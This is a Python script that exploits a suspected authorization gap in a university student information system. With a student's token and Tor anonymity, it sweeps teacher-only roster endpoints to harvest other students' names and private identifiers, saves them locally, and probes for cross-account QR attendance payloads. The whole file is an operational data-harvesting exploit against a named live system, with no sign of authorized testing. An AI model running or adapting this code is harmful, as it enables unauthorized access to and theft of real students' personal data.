#!/usr/bin/env python3
"""
SISi+ student-rosters harvest tool (sisi_harvest.py)
=====================================================
Target: the teacher journal roster — getGroupStudents returns each group's
students WITH their priv_hash (sih) per the teacher app (attendance is keyed
by student.priv_hash; roster rows = {priv_hash, firstName, lastName,
programName, ...}).

Status (2026-08-29, off-term): getGroupStudents is LIVE and accepts the
student token (200 [] — empty rosters; no 401). During the term, rosters
populate. Whether the student token then receives REAL roster rows (authz gap
= student reading teacher rosters + sih harvest) or [] (token-bound) is the
open question — this tool's first in-term run answers it.

Also folds in the QR-1 re-check: whether generateQRdata mints a REAL payload
for a teacher's lesson when called with the student token (cross-account QR).

All probes read-only GETs via Tor (ghost). Roster data = student PII -> saved
locally + gitignored, never committed.

Usage:
    python3 sisi_harvest.py --groups                 # print target (acid, groupid) list from plan
    python3 sisi_harvest.py --roster <acid> <gid>    # one-shot roster dump
    python3 sisi_harvest.py --sweep <acid> <lo> <hi> # iterate groupids, keep non-empty rosters
    python3 sisi_harvest.py --watch [--every 60] [--once]
        # in-term harness: sweep known targets + QR-1 probe on a loop;
        # on the first non-empty roster / QR payload, SAVE + alert. Ctrl-C stops.
"""
import argparse
import datetime
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost
from sisi import Client

ROOT = Path(__file__).parent
TEACH = "https://teach-sisi.num.edu.mn/api"
CURID = 5261
OUT = ROOT / "roster_harvest.jsonl"          # gitignored (student PII)


def load_auth():
    return json.load(open(ROOT / "auth_data.json"))


def plan_targets(c):
    """Group ids + acids from the student's own plan schedules."""
    tg = {}
    for pid in [30075, 26013, 9783, 39581, 41294, 38124]:
        try:
            sch = c.dispatch("redis-get-course-schedule", courseid=pid, curid=CURID) or []
        except Exception:
            sch = []
        for g in (sch[0].get("groups") or []) if sch else []:
            for sched in g.get("scheds") or []:
                acid = sched.get("acid")
                if acid:
                    tg.setdefault(acid, set()).add(g.get("id"))
    return tg


def roster(sess, H, acid, gid):
    r = sess.get(f"{TEACH}/journal/getGroupStudents",
                 params={"priv_hash": H["sih"], "acid": acid, "groupid": gid},
                 headers=H["H"], timeout=15)
    if r.status_code != 200:
        return None, r.status_code
    try:
        return r.json(), r.status_code
    except Exception:
        return None, r.status_code


def qr1_probe(sess, H, acid, gid, oid=1):
    """generateQRdata with student token + own sih (QR-1 re-check: payload? null?)."""
    r = sess.get(f"{TEACH}/journal/generateQRdata",
                 params={"priv_hash": H["sih"], "acid": acid, "groupid": gid, "oid": oid},
                 headers=H["H"], timeout=15)
    body = r.text[:120]
    return r.status_code, body


def save_roster(acid, gid, rows):
    rec = {"ts": datetime.datetime.now().isoformat(), "acid": acid, "groupid": gid,
           "count": len(rows), "rows": rows}
    with open(OUT, "a") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print(f"  💾 SAVED {len(rows)} rows -> {OUT}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--groups", action="store_true")
    ap.add_argument("--roster", nargs=2, type=int, metavar=("ACID", "GID"))
    ap.add_argument("--sweep", nargs=3, type=int, metavar=("ACID", "LO", "HI"))
    ap.add_argument("--watch", action="store_true")
    ap.add_argument("--every", type=int, default=60)
    ap.add_argument("--once", action="store_true")
    args = ap.parse_args()

    ghost.activate("tor")
    s = ghost.session()
    my = load_auth()
    H = {"H": {"Authorization": f"Bearer {my['access_token']}"}, "sih": my["sih"]}
    c = Client(token=my["access_token"], session=s)

    if args.groups:
        tg = plan_targets(c)
        for acid, gids in sorted(tg.items()):
            print(f"acid={acid} groups={sorted(gids)}")
        return

    if args.roster:
        acid, gid = args.roster
        rows, code = roster(s, H, acid, gid)
        print(f"getGroupStudents(acid={acid}, gid={gid}) -> {code} count={len(rows) if isinstance(rows, list) else '?'}")
        if isinstance(rows, list) and rows:
            print(json.dumps(rows[:3], ensure_ascii=False, indent=1))
            save_roster(acid, gid, rows)
        return

    if args.sweep:
        acid, lo, hi = args.sweep
        hits = 0
        for gid in range(lo, hi + 1):
            rows, code = roster(s, H, acid, gid)
            n = len(rows) if isinstance(rows, list) else 0
            if n:
                hits += n
                print(f"  gid={gid} -> {code} count={n}")
                save_roster(acid, gid, rows)
        print(f"sweep done: {hits} roster rows across {hi-lo+1} groups")
        return

    if args.watch:
        print(f"watch mode — every {args.every}s. targets from plan + neighborhood.")
        print("off-term: expect empty rosters; tool alerts when term data appears.")
        tg = plan_targets(c)
        acids = sorted(tg) or [181946]
        gids = set()
        for g in tg.values():
            gids |= g
        if not gids:
            gids = {35635, 35555, 35554, 35281, 35280}
        gids = sorted(gids)
        print(f"acids={acids} groups={gids}")
        last_alert = 0
        found_any = False
        while True:
            try:
                now = time.time()
                for acid in acids:
                    for gid in gids:
                        rows, code = roster(s, H, acid, gid)
                        n = len(rows) if isinstance(rows, list) else 0
                        if n:
                            found_any = True
                            print(f"🎯 ROSTER FOUND acid={acid} gid={gid} count={n}")
                            save_roster(acid, gid, rows)
                        # QR-1 re-check on the first group of each acid
                        if gid == gids[0]:
                            sc, body = qr1_probe(s, H, acid, gid)
                            if sc == 200 and "null" not in body and body.strip():
                                print(f"🎯 QR-1 PAYLOAD? acid={acid} gid={gid} -> {body[:100]}")
                        if args.once:
                            return
                if time.time() - last_alert > 600:
                    print(f"[{datetime.datetime.now():%H:%M:%S}] sweep ok — no roster data yet (off-term expected).")
                    last_alert = time.time()
                if args.once:
                    return
                time.sleep(args.every)
            except KeyboardInterrupt:
                print("stopped.")
                return
            except Exception as e:
                print(f"  err: {type(e).__name__} — retrying in {args.every}s")
                time.sleep(args.every)


if __name__ == "__main__":
    main()
